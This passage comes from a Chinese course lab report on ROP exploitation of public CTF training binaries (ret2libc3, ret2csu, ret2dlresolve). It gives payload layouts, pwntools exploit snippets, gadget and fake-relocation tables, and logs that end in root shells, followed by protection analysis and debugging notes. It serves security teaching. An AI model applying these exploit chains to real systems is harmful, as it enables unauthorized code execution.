ret2libc2 先通过已有输入函数向可写内存写入参数字符串，再调用目标函数，不依赖二进制中预先存在的字符串。需要注意 `gets` 读到换行符才返回，因此第二次输入需单独成行；若将参数与后续命令合并为一行，`gets` 会将整行内容写入 `buf2`。本实验在 AUTO 模式下先单独发送字符串，待子进程接管标准输入后再发送验证命令。

# 9 ret2libc3

## 9.1 题目与保护

ret2libc3 把 `system` 和 `/bin/sh` 都删掉了，只留下 `gets`。要获得 shell，必须先泄露 libc 地址，再计算 `system` 与 `/bin/sh` 的运行时地址。靶场是 32 位、No PIE、Partial RELRO、NX，ASLR 开启。

`checksec`：`NX enabled`、`No PIE`、`Partial RELRO`、`No canary`。

## 9.2 泄露 __libc_start_main

`__libc_start_main` 是程序启动时由 libc 调用的函数，它的 GOT 表项在程序运行后已经被解析为 libc 中的真实地址。`puts` 可以输出这个地址：

```text
[A × 112]
[puts@plt] [_start] [__libc_start_main@got]
```

`puts` 打印 4 字节地址后返回 `_start`，程序重新执行 `main` 以便触发第二次溢出。由于 `puts` 按 C 字符串输出直至遇到 `\x00`，4 字节地址后可能紧跟其他 GOT 字节，因此采用 `recv(4)` 精确读取泄露地址，再通过下一次提示字符串完成同步。`basic/ret2libc3/exploit.py` 的处理如下：

```python
leak = u32(p.recv(4))
base = leak - libc.symbols["__libc_start_main"]
p.recvuntil(b"Can you find it !?")   # 等 _start 重跑 main
p.sendline(stage2)
```

## 9.3 libc 基址与偏移

libc 的 ASLR 只随机化基址，页内偏移固定。已知 `__libc_start_main` 在 libc 中的偏移为 `0x1ade0`，则：

```text
libc_base = leaked - 0x1ade0
system    = libc_base + 0x41780
/bin/sh   = libc_base + 0x18e363
```

这些偏移可以用 `readelf -s /lib/i386-linux-gnu/libc.so.6` 或 pwntools 的 `libc.symbols`/`libc.search` 得到。不同版本的 libc 偏移不同，不能用错。报告中的运行结果：

```text
[*] leaked __libc_start_main = 0x40852de0
[*] libc base = 0x40838000
[*] maps: 40838000-40851000 ... /usr/lib/i386-linux-gnu/libc-2.31.so
[*] libc base = 0x40838000, system = 0x40879780, /bin/sh = 0x409c6363
```

`/proc/<pid>/maps` 的 libc 起始地址与计算出的 `0x40838000` 一致，验证了泄露值与偏移计算的正确性。在 qemu-user 模拟环境下，32 位 libc 的映射地址位于 `0x408xxxxx` 附近（原生 Linux 通常位于 `0xf7xxxxxx`），地址空间排布不同，但基址加偏移的计算方式一致。

## 9.4 第二次劫持

第二次溢出只需要：

```text
[A × 112] [system] [0xdeadbeef] [binsh]
```

运行结果：

```text
uid=0(root) gid=0(root) groups=0(root)
PWNED_ret2libc3
```

## 9.5 libc 版本匹配与工具

ret2libc3 的地址计算依赖目标运行环境的 libc 版本。本实验使用容器内的 glibc 2.31，与课件第 45 页的 `libc6-i386 v2.31` 保持一致。若缺少靶机 libc 文件，可借助 libc-database、LibcSearcher 等工具根据符号名与低 12 位页内偏移进行匹配，其命中率取决于数据库覆盖度。本实验直接使用容器内对应的 libc 文件计算偏移。

此外，`puts` 的输出以 `\x00` 结尾，直接调用 `recvline` 容易将后续提示一并读入，仅调用 `recv(4)` 则可能将多余字节残留在输入缓冲区中影响第二次写入时序。本实验通过 `recv(4)` 读取地址并结合 `recvuntil` 等待第二次提示字符串来保持交互同步。

# 10 中级 ROP：ret2csu

## 10.1 题目与保护

中级部分选择 CTF-wiki medium-rop 中的 ret2csu，靶场是 hitcon level5。它是 64 位、No PIE、仅开启 NX 的 ELF，`vulnerable_function` 中有一个明显的栈溢出：

```asm
400566 <vulnerable_function>:
  400566: push   rbp
  400567: mov    rbp,rsp
  40056a: add    rsp,0xffffffffffffff80
  40056e: lea    rax,[rbp-0x80]
  400572: mov    edx,0x200
  400577: mov    rsi,rax
  40057a: mov    edi,0x0
  40057f: call   400440 <read@plt>
  400584: nop
  400585: leave
  400586: ret
```

`buf` 在 `rbp-0x80`，返回地址在 `rbp+8`，偏移为 `0x88 = 136`。程序里既没有 `system`，也没有 `/bin/sh`，但有 `write`、`read` 的 PLT，以及 `__libc_csu_init` 的通用 gadget。

`checksec`：`amd64-64-little`、`NX enabled`、`No PIE (0x400000)`、`Partial RELRO`、`No canary`。

## 10.2 为什么需要 ret2csu

64 位 System V 调用约定用寄存器传参：`rdi`、`rsi`、`rdx`、`rcx`、`r8`、`r9`。如果程序里没有足够的 `pop rdi; ret`、`pop rsi; ret`、`pop rdx; ret`，就很难直接调用 `write(1, got, 8)` 这样的函数。`__libc_csu_init` 是 GCC 为 C 程序生成的初始化函数，几乎每个动态链接的 x86-64 程序都有；它的尾部可以弹出 6 个寄存器，中部可以把 `r13/r14/r15d` 放进 `rdx/rsi/rdi`，并间接调用 `[r12+rbx*8]`。这就是 ret2csu 的通用性来源。

关键片段：

```asm
400600: mov rdx,r13
400603: mov rsi,r14
400606: mov edi,r15d
400609: call QWORD PTR [r12+rbx*8]
40060d: add rbx,0x1
400611: cmp rbx,rbp
400614: jne 400600
400616: add rsp,0x8
40061a: pop rbx
40061b: pop rbp
40061c: pop r12
40061e: pop r13
400620: pop r14
400622: pop r15
400624: ret
```

若设置 `rbx=0`、`rbp=1`，`add rbx, 0x1` 后 `rbx == rbp`，跳过 `jne` 循环，随后执行 `add rsp, 0x8`（与函数序言中的 `sub rsp, 0x8` 配对）以及 6 条 `pop` 指令，最后通过 `ret` 跳转到下一个目标地址。

## 10.3 三阶段利用

目标是 `execve("/bin/sh", NULL, NULL)`，但程序里没有 `execve` 的 PLT，也没有 `/bin/sh`。分三步：

1. `write(1, write@got, 8)` 泄露 `write` 的运行时地址，算出 libc base，进而得到 `execve` 地址。
2. `read(0, bss, 16)` 把 `execve` 地址和 `/bin/sh\0` 写入 bss。
3. `execve(bss+8, NULL, NULL)`，其中 `bss` 处存的是 `execve` 地址，`bss+8` 处是字符串。

每一步都返回 `main`，重新触发 `read`，所以可以分三次发送 payload。

![图 8　ret2csu：csu gadget 与三阶段利用](figures/fig06_ret2csu.png)

`csu` 辅助函数：

```python
OFFSET = 0x88
CSU_FRONT = 0x400600
CSU_END = 0x40061A

payload = flat([
    b"A" * OFFSET,
    p64(CSU_END),
    p64(rbx), p64(rbp), p64(r12), p64(r13), p64(r14), p64(r15),
    p64(CSU_FRONT),
])
payload += b"B" * 0x38 + p64(last)
```

`0x38` 是 `add rsp,0x8` 加 6 个 `pop` 的总长度（8 + 48 = 56 = 0x38），之后才是下一个返回地址。

三个阶段的调用参数：

| 阶段 | r12（调用目标） | rdi/r15d | rsi/r14 | rdx/r13 | 返回 |
| --- | --- | --- | --- | --- | --- |
| 1 | `write@got` | 1 | `write@got` | 8 | `main` |
| 2 | `read@got` | 0 | `bss` | 16 | `main` |
| 3 | `bss`（存放 execve） | `bss+8` | 0 | 0 | `main` |

第 3 阶段调用的是 `[bss]`，即第 2 阶段写入的 `execve` 地址；参数 `rdi=bss+8` 指向 `/bin/sh`。

## 10.4 运行结果

```text
[*] write@got = 0x601018, read@got = 0x601020, bss = 0x601040
[*] csu front = 0x400600, csu end = 0x40061a
[*] 阶段 1：write(1, write@got, 8) 泄露 libc
[*] leaked write = 0x7fffff6e6280
[*] libc base = 0x7fffff5d8000, execve = 0x7fffff6bb170
[*] 阶段 2：read(0, bss, 16) 写入 execve 地址与 /bin/sh
[*] 阶段 3：execve(bss+8, NULL, NULL)
...
uid=0(root) gid=0(root) groups=0(root)
PWNED_ret2csu
```

## 10.5 讨论与改进

ret2csu 的优点是通用：只要程序包含 `__libc_csu_init`，即可在缺少 `pop rdi/rsi/rdx` 片段的情况下控制前三个参数。缺点是 payload 较长（每阶段约 `0x100` 字节），当可读入长度受限时需提前控制 `rbx`/`rbp` 或拆分阶段。CTF-wiki 的 medium-rop 页面讨论了提前控制 `rbx`/`rbp` 与多次复用等优化方式；本题 `read` 允许读入 `0x200` 字节，因此采用直接的三阶段构造。

另一个细节是 libc 版本。靶场目录中附带了 2.23 版本的 `libc.so.6`，容器实际加载的是 2.31 版本。本实验通过泄露 `write` 地址并结合容器内本机 libc 偏移计算 `execve` 地址，只要运行环境与 `LIBC` 指向的库文件一致即可工作。报告中的 `leaked write` 与 `libc base` 为一次实际运行的输出，ASLR 会改变运行时基址，但 `write` 与 `execve` 之间的偏移固定。

## 10.6 栈布局的算术与调试要点

`csu` payload 的每一段都有明确用途，长度可以逐段相加：

| 区段 | 长度（字节） | 作用 |
| --- | --- | --- |
| `A × 0x88` | 136 | 填满 `buf[128]` + saved rbp |
| `csu_end` | 8 | `pop rbx/rbp/r12/r13/r14/r15` 的入口 |
| 六个寄存器值 | 48 | 依次是 rbx、rbp、r12、r13、r14、r15 |
| `csu_front` | 8 | 进入 gadget 中部，设置 rdx/rsi/rdi 并 call |
| `0x38` 填充 | 56 | `add rsp,8` + 6 个 `pop` 的消耗 |
| `last` | 8 | 下一阶段的 `main` 或返回地址 |
| 合计 | 264（0x108） | 小于漏洞 `read` 的 0x200 |

`0x38` 字节填充对应 `csu_front` 尾部的栈消耗：`call [r12+rbx*8]` 返回后，`add rsp, 8` 跳过 8 字节，随后 `pop rbx/rbp/r12/r13/r14/r15` 消耗 48 字节，合计 56（`0x38`）字节。填充长度必须精确匹配，否则 `ret` 会跳转到错误地址。

在 `0x400609`（`call [r12+rbx*8]`）处，三个阶段期望的寄存器如下：

| 阶段 | rdi（r15d） | rsi（r14） | rdx（r13） | r12 | rbx / rbp |
| --- | --- | --- | --- | --- | --- |
| 1 | 1 | `write@got` | 8 | `write@got` | 0 / 1 |
| 2 | 0 | `bss` | 16 | `read@got` | 0 / 1 |
| 3 | `bss+8` | 0 | 0 | `bss` | 0 / 1 |

`mov edi, r15d` 会将 `rdi` 的高 32 位清零，由于 No PIE 下 `bss+8`（`0x601048`）位于低 32 位地址空间，截断后仍为完整地址。`rbp=1` 使 `cmp rbx, rbp` 在 `rbx` 从 0 增至 1 后相等从而退出循环，避免继续间接调用非法地址。

## 10.7 与 ret2libc 的对照

ret2libc1/2/3 位于 32 位架构，按栈传递参数，只需排布 `[esp]` 与 `[esp+4]`；ret2csu 位于 64 位架构，按寄存器传递参数，需要控制 `rdi`、`rsi`、`rdx`。由于靶场缺少单独的 `pop rdi/rsi/rdx; ret` 短片段，本实验借助编译器在 `__libc_csu_init` 中生成的通用指令序列完成多寄存器赋值；若目标二进制中不包含该函数，则需改用短 gadget 组合、ret2dlresolve 或 SROP 等方式。

# 11 高级 ROP：ret2dlresolve

## 11.1 题目与目标

高级部分选择 CTF-wiki advanced-rop 中的 ret2dlresolve，靶场是 2015-XDCTF-pwn200（`main.c`）。它是 32 位、No PIE、Partial RELRO、NX，`vuln` 中 `read(0, buf, 0x100)` 存在栈溢出，缓冲区在 `ebp-0x6c`，返回地址偏移 112。

该靶场不包含 `system` 与 `/bin/sh`，实验目标是在不泄露 libc 基址的前提下，构造伪造重定位项与符号项，由动态链接器解析并调用 `system`。

`checksec`：`i386-32-little`、`NX enabled`、`No PIE`、`Partial RELRO`、`No canary`。

## 11.2 动态链接器的解析过程

第一次调用某个 libc 函数时，对应的 GOT 表项尚未解析，仍指向 PLT 桩中的延迟绑定指令：

```asm
; 以 read@plt 为例
jmp *read@got
push reloc_index
jmp plt0
```

`plt0` 把 `link_map` 压栈，跳到 `_dl_runtime_resolve(link_map, reloc_index)`。解析器从 `link_map` 的 `.dynamic` 中取出：

- `DT_SYMTAB`：动态符号表 `.dynsym`
- `DT_STRTAB`：动态字符串表 `.dynstr`
- `DT_JMPREL`：PLT 重定位表 `.rel.plt`
- `DT_VERSYM`：符号版本表 `.gnu.version`

然后：

1. 用 `reloc_index` 定位 `Elf32_Rel`，取出 `r_offset` 和 `r_info`。
2. `r_info >> 8` 得到符号下标，定位 `Elf32_Sym`。
3. `st_name` 是相对 `DT_STRTAB` 的偏移，用来取符号名字符串。
4. 用符号名在 libc 中查找地址，写回 `r_offset`，再跳过去执行。

在 Partial RELRO 配置下，`.dynamic` 为只读，无法直接修改 `DT_STRTAB`；由于 `_dl_runtime_resolve` 未校验 `reloc_index` 是否落在 `.rel.plt` 内以及符号下标是否落在 `.dynsym` 内，可将 `reloc_index` 指向 `.bss` 中构造的 `Elf32_Rel`，令 `r_info` 指向 `.bss` 中构造的 `Elf32_Sym`，并使 `st_name` 指向构造的符号名字符串 `"system"`，从而由动态链接器按正常流程完成符号解析。

## 11.3 伪造布局

本实验的 bss 伪造区从 `base = 0x0804c828` 开始，布局如下：

![图 9　ret2dlresolve：在 bss 伪造重定位项、符号和字符串](figures/fig07_ret2dlresolve.png)

| 偏移 | 内容 | 作用 |
| --- | --- | --- |
| `base+0x00` | `plt0`、`reloc_index`、假返回、`/bin/sh` | 第二段 ROP 的头部 |
| `base+0x10` | `Elf32_Rel`（`r_offset=write@got`，`r_info=(index<<8)|7`） | 伪造重定位项 |
| `base+0x18` | 8 字节对齐填充 | 让 `fake_sym` 16 字节对齐 |
| `base+0x24` | `Elf32_Sym`（`st_name`、`st_info=0x12`） | 伪造符号 |
| `base+0x34` | `"system\0"` | 伪造字符串 |
| `base+0x80` | `"/bin/sh\0"` | system 的参数 |

第一段 ROP 只做两件事：把第二段 payload 读到 `base`，然后栈迁移到 `base`：

```python
rop = ROP(elf)
rop.read(0, base, 0x100)
rop.migrate(base)
stage1 = b"A" * 112 + rop.chain()
```

`migrate` 用 `pop ebp; ret` + `leave; ret` 把 `esp` 设到 `base`，第二段 payload 的第一个 dword 就是新的栈顶。第二段：

```text
[plt0] [reloc_index] [0xdeadbeef] [binsh]
[Elf32_Rel] [填充] [Elf32_Sym] ["system\0"] ... [binsh]
```

`_dl_runtime_resolve` 解析出 `system` 后，把它写回 `write@got`，然后跳到 `system`；此时栈上的 `[esp]` 是 `0xdeadbeef`，`[esp+4]` 是 `binsh`，正好符合 `system(binsh)` 的 cdecl 布局。

## 11.4 符号版本表检查与布局搜索

glibc 的 `_dl_fixup` 在解析符号时会检查版本表：

```c
if (l->l_info[VERSYMIDX(DT_VERSYM)] != NULL) {
    const ElfW(Half) *vernum = (const void *)D_PTR(l, l_info[VERSYMIDX(DT_VERSYM)]);
    ElfW(Half) ndx = vernum[ELFW(R_SYM)(reloc->r_info)] & 0x7fff;
    version = &l->l_versions[ndx];
    if (version->hash == 0)
        version = NULL;
}
```

伪造的符号下标 `index` 较大（`0x464`），`VERSYM[index]` 会读取 `.gnu.version` 之后的只读数据。若该值为 2，对应 `l_versions[2]`（`GLIBC_2.0`），解析器会按版本名匹配导致失败或异常；若下标越界，访问 `l_versions[ndx]` 会触发非法内存访问。CTF-wiki 教程通过调整 `base_stage` 使 `0x080487c2` 处的 16 位值为 0，从而令 `version=NULL`。

本实验在 `.bss` 范围内动态搜索可用布局：枚举 `base` 和 `off_sym`，满足以下条件：

- `(base + off_sym - dynsym) % 16 == 0`（符号 16 字节对齐）；
- `VERSYM + 2*index` 处的 16 位值为 0 或 1（`l_versions[0/1].hash == 0`，`version=NULL`）；
- 伪造结构能放进 0x100 字节。

实现在 `advanced/ret2dlresolve/exploit.py` 的 `find_layout()` 中。本次运行选中的是：

```text
[*] bss = 0x804c028, base = 0x804c828
[*] VERSYM[0x464] = 0 -> version=NULL
[*] fake reloc @ 0x804c838, fake sym @ 0x804c84c, "system" @ 0x804c85c
[*] reloc_index = 0x44d4, r_info = 0x46407, st_name = 0x45b0
[*] stage1 = 144 bytes, stage2 = 136 bytes
```

动态搜索能适应不同编译结果下 `.gnu.version` 的地址变化，脚本可自动定位满足条件的 `base`。

## 11.5 运行结果

```text
[*] Loading gadgets for '/lab/targets/main_partial_relro_32'
...
uid=0(root) gid=0(root) groups=0(root)
PWNED_ret2dlresolve
```

`LD_DEBUG=bindings` 可用于观察动态链接器的绑定过程。调试中可以看到解析器完成目标符号绑定；由于 `system` 返回后进程跳至占位返回地址退出，该输出在部分运行中可能未完整刷盘，因此以布局日志与最终执行结果作为主要验证依据，`LD_DEBUG` 用作辅助调试。

## 11.6 与工具实现的对比

CTF-wiki 的高级 ROP 页面同时给出了 roputils 和 pwntools 的自动化实现。本实验采用手工构造，原因如下：

- 手工构造可以明确 `Elf32_Rel`、`Elf32_Sym`、`st_name`、`r_info` 与 `reloc_index` 各自的计算关系。
- 发生版本表越界或对齐错误时，手工实现便于直接定位到具体偏移和字段。
- 动态搜索逻辑能够适配不同编译环境下的节地址，避免固定地址失效。

在已有工具方面，pwntools 的 `Ret2dlresolvePayload` 与 roputils 的 `rop.dl_resolve` 可自动生成所需结构体，使用时需注意目标程序的 RELRO 类型、架构、可读入长度以及对齐要求。

## 11.7 讨论

ret2dlresolve 无需泄露 libc 地址，直接利用动态链接器的延迟绑定机制完成目标符号解析。其成立需满足以下条件：

- 目标程序为 Partial RELRO 或 No RELRO（Full RELRO 在启动时完成全部绑定并将 GOT 设为只读）。
- 具备足够大的可写内存区域以及栈迁移能力（本题使用 `read` 配合 `leave; ret`）。
- 构造的符号下标满足目标 glibc 中 `_dl_fixup` 的版本表检查。
- 存在可调用的 PLT0 解析入口以及可写的 `r_offset`（GOT 表项）。

上述条件在本题靶场中均满足，因此可在无信息泄露的情况下完成利用，但实现过程高度依赖对 ELF 动态链接结构与 glibc 解析流程的掌握。

# 12 防护矩阵与利用条件

下表汇总了八个案例在利用过程中所需的控制点、泄露信息、内存属性及对应的保护配置。

| 案例 | 需要控制的地址 | 需要泄露的地址 | 依赖的可写/可执行属性 | 关键保护 |
| --- | --- | --- | --- | --- |
| ret2text | 返回地址 | 无 | 代码段可执行 | No PIE，NX |
| ret2shellcode | 返回地址 + buf2 | 无 | buf2 可写可执行 | NX 关闭/数据段 RWE |
| ret2syscall | 返回地址 | 无 | 静态链接 gadget | No PIE，NX |
| ret2libc1 | 返回地址 | 无 | GOT/PLT 可解析 | Partial RELRO，NX |
| ret2libc2 | 返回地址 + buf2 | 无 | bss 可写 | Partial RELRO，NX |
| ret2libc3 | 返回地址 ×2 | `__libc_start_main` | GOT 可读，bss 可写 | ASLR，Partial RELRO |
| ret2csu | 返回地址 ×3 | `write` | bss 可写 | ASLR，No PIE，NX |
| ret2dlresolve | 返回地址 + bss | 无（不泄露 libc） | bss 可写，GOT 可写 | Partial RELRO，NX |

## 12.1 ASLR 与 PIE 的区别

ASLR 随机化的是进程运行期映射区域的基址（包括栈、堆、mmap 与共享库），PIE 随机化的是可执行文件本身的代码与数据加载基址：

- No PIE + ASLR：可执行文件代码段地址固定，libc 地址随机。ret2text、ret2syscall、ret2libc1 与 ret2libc2 中的程序段地址可直接确定；ret2libc3 与 ret2csu 需要先泄露 libc 地址。
- PIE + ASLR：可执行文件与 libc 的基址均随机化，使用程序内 gadget 前也需要先泄露代码段地址。本实验靶场均未开启 PIE。

## 12.2 RELRO 与 GOT

Partial RELRO 将 `.dynamic` 等节设为只读，但 GOT 仍保持可写；Full RELRO 在程序启动时解析全部符号并将 GOT 设为只读。本实验靶场均为 Partial RELRO：

- ret2libc3 通过读取 GOT 表项泄露已解析的 libc 函数地址。
- ret2dlresolve 将动态链接器解析的结果写回 `write@got`，也可将 `r_offset` 指向其他可写地址。

在 Full RELRO 环境下，GOT 不可写且关闭了延迟绑定，需改用其他利用路径。

## 12.3 Canary 与 CET

本实验靶场均未开启 Stack Canary，溢出覆盖返回地址时无需处理栈保护值校验。若目标启用 Canary，通常需先泄露校验值，或改用不经过栈返回地址的控制流劫持方式（如函数指针覆写）。

CET（IBT/SHSTK）属于硬件与编译器协同提供的控制流保护机制。`ret2dlresolve` 编译时显式指定 `-fcf-protection=none`，以生成与教程一致的传统 i386 PLT 布局。若运行环境与二进制均启用 IBT，间接跳转目标必须以 `endbr32`/`endbr64` 指令开头，传统 ROP 中的大量 gadget 将无法作为间接跳转目标。

## 12.4 实验完成情况对照

按课程要求逐项对照如下：

| 要求 | 本实验完成情况 |
| --- | --- |
| 复现课堂 4~5 种 ROP | 完成 6 种：ret2text、ret2shellcode、ret2syscall、ret2libc1/2/3 |
| 中高级 ROP 任选一题，正文 4 页以上 | 中级 ret2csu 与高级 ret2dlresolve 均已完成，两节正文均达 4 页 |
| 32 位与 64 位 | 6 个 i386 基础题 + 1 个 amd64 中级题 + 1 个 i386 高级题 |
| ASLR 泄露 | ret2libc3、ret2csu 均通过运行期地址泄露计算 libc 基址 |
| 可复现 | 提供 Dockerfile、run.sh、collect_evidence.sh、run_all.py |
| 完整 Git 记录 | 按题目拆分提交，报告记录源码提交号 |
| 视频演示 | 另附演示视频 `宋禹彤_202628015059017_ex2A_play.mp4` |

# 13 调试问题与工具对比

本节记录实验过程中遇到的环境差异与调试问题，并对比各类辅助工具的适用范围。

## 13.1 ret2shellcode：RW 与 RWX 的差异

初次运行原版 `ret2shellcode` 时，发送 payload 后程序输出 `bye bye ~` 随即触发 `SIGSEGV`。查看 `/proc/<pid>/maps` 发现 `0x0804a080` 位于 `rw-p` 页，缺少可执行权限。对照 ELF program header 与课件第 27 页的 `checksec` 输出可以确认，当前 ctf-challenges 仓库中的二进制数据段未设置 `PF_X` 标志，而课件对应环境的数据段具备 `RWX` 权限。

本实验通过 `patch_rwx.py` 仅修改对应 `PT_LOAD` 段的 `p_flags`，并保留原二进制作为对照。复现二进制实验时，需要核对目标文件的哈希与 program header 权限。

## 13.2 Apple Silicon 上的 gdb

在容器内直接运行 `gdb ./ret2text` 会报错 `Couldn't get registers: Input/output error`。排查过程中为容器添加 `--cap-add=SYS_PTRACE --security-opt seccomp=unconfined` 参数，并在 64 位 `level5` 上复测，报错依旧。原因在于 Apple Silicon 平台上的 `linux/amd64` 用户态模拟不支持 `ptrace` 系统调用。

解决办法是改用 qemu-user 内置的 gdbstub。使用过程中需注意：qemu gdbstub 仅接受单个 TCP 连接，不能预先用 `/dev/tcp` 探测端口，否则会占满连接导致 gdb 无法接入。`tools/gdb_qemu.sh` 采用等待 `0.5s` 后直接连接的方式，并根据 ELF 位宽自动选择 `$esp` 或 `$rsp` 查看栈内容。

## 13.3 ret2libc3：输出截断与交互时序

`puts` 按以 `\x00` 结尾的字符串方式输出内存内容，而 GOT 表项为 4 字节，紧随其后的其他表项字节若不含零字节会被一并输出。初次实现使用 `recvline` 读取，导致地址与后续提示混在同一行；改为 `recv(4)` 精确读取 4 字节地址，并配合 `recvuntil` 等待第二次 `Can you find it !?` 提示后再发送第二阶段 payload，解决了读取错位与 qemu 模拟环境下的交互时序问题。

## 13.4 ret2csu：libc 版本与 `execve` 偏移

靶场目录附带了 2.23 版本的 libc，而容器实际加载的是 2.31 版本。若直接套用 2.23 的 `execve` 偏移，由泄露的 `write` 地址反推得到的基址与目标地址均会出错。本实验统一以容器内本机 libc 计算偏移，并在脚本中校验 libc 基址页对齐；更换运行环境时，只需将 `LIBC` 指向对应共享库即可。

## 13.5 ret2dlresolve：版本表与对齐

初期沿用教程固定的 `base_stage` 与 `0x080487c2` 运行时，进程在 `ld-linux.so.2` 内部崩溃，原因是重新编译后 `.gnu.version` 的地址变化，导致 `VERSYM[index]` 不再指向 0。改进后的脚本改为动态搜索：

- 枚举 `base` 与 `off_sym`；
- 保证伪造符号项满足 16 字节对齐；
- 读取 `VERSYM + 2*index` 处的 16 位值，仅保留值为 0 或 1 的候选位置；
- 确保伪造结构整体位于 `0x100` 字节读入范围内。

调试中还遇到一次对齐条件写错的问题：最初误对 `base` 本身检查 16 字节对齐，导致可用的 `0x0804c828` 被过滤。实际上要求 16 字节对齐的是符号项相对 `.dynsym` 起始地址的偏移 `base + off_sym - dynsym`，修正该条件后即可正确找到可用布局。

## 13.6 工具对比

| 工具/方法 | 本实验用法 | 优点 | 局限 |
| --- | --- | --- | --- |
| ROPgadget | 搜索 `pop/int/string` | 快，输出直观 | 静态二进制 gadget 多，需要过滤 |
| pwntools `ROP` | 构造 `read`/`write` 链、`migrate` | 自动处理调用约定与对齐 | 复杂链可能生成多余 gadget |
| pwntools `ELF` | 读 PLT/GOT/符号/段权限 | 与 exploit 同一套 API | 依赖 ELF 结构完整 |
| 手工构造 | ret2dlresolve | 理解每个字段，可自适应 | 代码量大，易错 |
| 原生 gdb | 不适用于本环境 | 功能完整 | Apple Silicon 模拟不支持 ptrace |
| qemu gdbstub | 所有 gdb 证据 | 可用、可脚本化 | 只能单连接，速度慢 |
| libc-database/LibcSearcher | 未作为主路径 | 可匹配未知 libc | 数据库/网络依赖，偏移可能不准 |
| 本地 libc + 偏移 | ret2libc3、ret2csu | 精确、可复现 | 需要知道目标 libc 版本 |

## 13.7 实验范围说明

本实验的覆盖边界如下：

- 未涉及 PIE 下的代码基址泄露（本实验靶场均为 No PIE）。
- 未涉及 Stack Canary 绕过（本实验靶场均未开启 Canary）。
- 所有脚本均在本地通过 `process()` 运行，未涉及远程网络利用。
- 高级 ROP 部分选择 32 位 ret2dlresolve，未展开 64 位 ret2dlresolve 与 SROP。
- 本实验靶场为 Partial RELRO，未涉及 Full RELRO 下的绕过方式。
- 未涉及现代 glibc 堆利用（属于实验 2B 范围）。

若将脚本迁移至其他靶场，需根据目标二进制的保护配置与 libc 版本重新调整参数。

# 14 方法论与结论

## 14.1 通用分析流程

八道题的分析与构造过程可归纳为五个步骤（图 10）：

![图 10　从保护/漏洞到可验证 ROP 链的方法](figures/fig09_methodology.png)

1. **信息收集**：使用 `file`、`checksec`、`readelf -h -l -S -d -r` 确认目标架构、链接方式、保护机制与各段权限。
2. **定位原语**：通过反汇编与调试确认溢出偏移，检索可用的 gadget、PLT/GOT 表项、可写 `.bss` 区域及字符串。
3. **构造利用链**：依据调用约定排布栈帧，核对 gadget 弹出顺序、栈对齐、栈平衡以及返回地址槽位。
4. **运行验证**：借助 gdbstub 查看关键断点处的寄存器与栈状态，运行 `AUTO=1` 模式并结合 `/proc/<pid>/maps` 交叉核对基址。
5. **记录归档**：保存调试输出、自动化验证结果与文件哈希，记录环境差异与适用条件。

## 14.2 不同利用手法的对比

从各题的演进关系可以看出不同 ROP 手法的适用场景：

- **ret2libc1 / ret2libc2 / ret2libc3**：依次递进减少程序内置条件。具备 `system@plt` 与 `/bin/sh` 时直接调用；缺少 `/bin/sh` 时先调用输入函数写入 `.bss`；两者皆缺时先泄露 GOT 中已解析的 libc 函数地址，再计算运行时地址并二次劫持。
- **ret2csu 与 32 位 ret2libc**：32 位按栈传参，64 位按寄存器传参；当 64 位二进制缺少独立的 `pop rdi/rsi/rdx; ret` 片段时，可利用 `__libc_csu_init` 通用片段一次性控制多寄存器参数。
- **ret2dlresolve 与 ret2libc3**：两者均在缺少 `system` 的动态链接程序中获取目标函数；ret2libc3 依赖信息泄露加二次溢出，ret2dlresolve 在 Partial RELRO 条件下构造伪造重定位与符号结构，由动态链接器直接解析并调用 `system`。

## 14.3 结论

本实验在 Ubuntu 20.04 / glibc 2.31 的 `linux/amd64` 容器中完成了全部八个栈溢出与 ROP 案例：

- 六个基础 ROP 案例均完成复现并在 `evidence/verify.json` 中通过自动化校验（`all_passed: true`）。
- 中级 ret2csu 完成了三阶段 `write`/`read`/`execve` 利用链。
- 高级 ret2dlresolve 在 Partial RELRO 与 glibc 2.31 环境下实现了动态布局搜索与伪造符号解析。
- 全部脚本通过 `tools/run_all.py` 统一验证，反汇编、保护矩阵、调试记录、运行日志与文件哈希均已归档。

环境与调试方面的实践结果表明：在 Apple Silicon 宿主机运行 `linux/amd64` 容器时，可通过 qemu-user gdbstub 替代原生 `ptrace` 完成断点与寄存器调试；在复现历史靶场时，需要通过 ELF program header 核对段权限，确认 `ret2shellcode` 数据段是否具备执行权限。

## 14.4 实验边界与合规说明

本实验所有操作均在本地隔离容器内针对公开教学靶场完成，仅用于课程学习与系统安全机制分析。堆利用、远程网络利用及 PIE/Canary 绕过等内容超出本实验范围。

# 附录 A　哈希与保护矩阵

## A.1 靶场哈希

完整清单见 `evidence/hashes.txt`。下表是报告生成时的关键文件（SHA-256 前 16 位）：

| 文件 | SHA-256（前 16 位） |
| --- | --- |
| `targets/ret2text` | `edf54bc12bb24c98` |
| `targets/ret2shellcode` | `ef0b9645c0c5609d` |
| `targets/ret2shellcode_rwx` | `2815c4e76c071578` |
| `targets/ret2syscall` | `d0886c2165237b99` |
| `targets/ret2libc1` | `c5603c89e49279a6` |
| `targets/ret2libc2` | `dbad0d8698945060` |
| `targets/ret2libc3` | `f3683777aae2eb28` |
| `targets/level5` | `16c4c3a872b2cf50` |
| `targets/main_partial_relro_32` | 见 `evidence/hashes.txt` |

## A.2 checksec 摘要

```text
ret2text        i386  NX on   No PIE  Partial RELRO  No canary
ret2shellcode   i386  NX off  No PIE  Partial RELRO  No canary  (原始数据段 RW)
ret2shellcode_rwx i386 NX off No PIE  Partial RELRO  No canary  (数据段 RWE)
ret2syscall     i386  NX on   No PIE  Partial RELRO  No canary  (static)
ret2libc1       i386  NX on   No PIE  Partial RELRO  No canary
ret2libc2       i386  NX on   No PIE  Partial RELRO  No canary
ret2libc3       i386  NX on   No PIE  Partial RELRO  No canary
level5          amd64 NX on   No PIE  Partial RELRO  No canary
main_partial_relro_32 i386 NX on No PIE Partial RELRO No canary
```

## A.3 自动验证汇总

`evidence/verify.json` 的关键字段：

```json
{
  "all_passed": true,
  "cases": [
    {"name": "ret2text", "returncode": 0, "passed": true},
    {"name": "ret2shellcode", "returncode": 0, "passed": true},
    {"name": "ret2syscall", "returncode": 0, "passed": true},
    {"name": "ret2libc1", "returncode": 0, "passed": true},
    {"name": "ret2libc2", "returncode": 0, "passed": true},
    {"name": "ret2libc3", "returncode": 0, "passed": true},
    {"name": "ret2csu", "returncode": 0, "passed": true},
    {"name": "ret2dlresolve", "returncode": 0, "passed": true}
  ]
}
```

# 附录 B　关键日志

## B.1 ret2text 的偏移（qemu gdbstub）

```text
Breakpoint 1, 0x080486ae in main () at ret2text.c:24
ebp            0xffffed68          0xffffed68
eax            0xffffecfc          -4868
esp            0xffffece0          0xffffece0
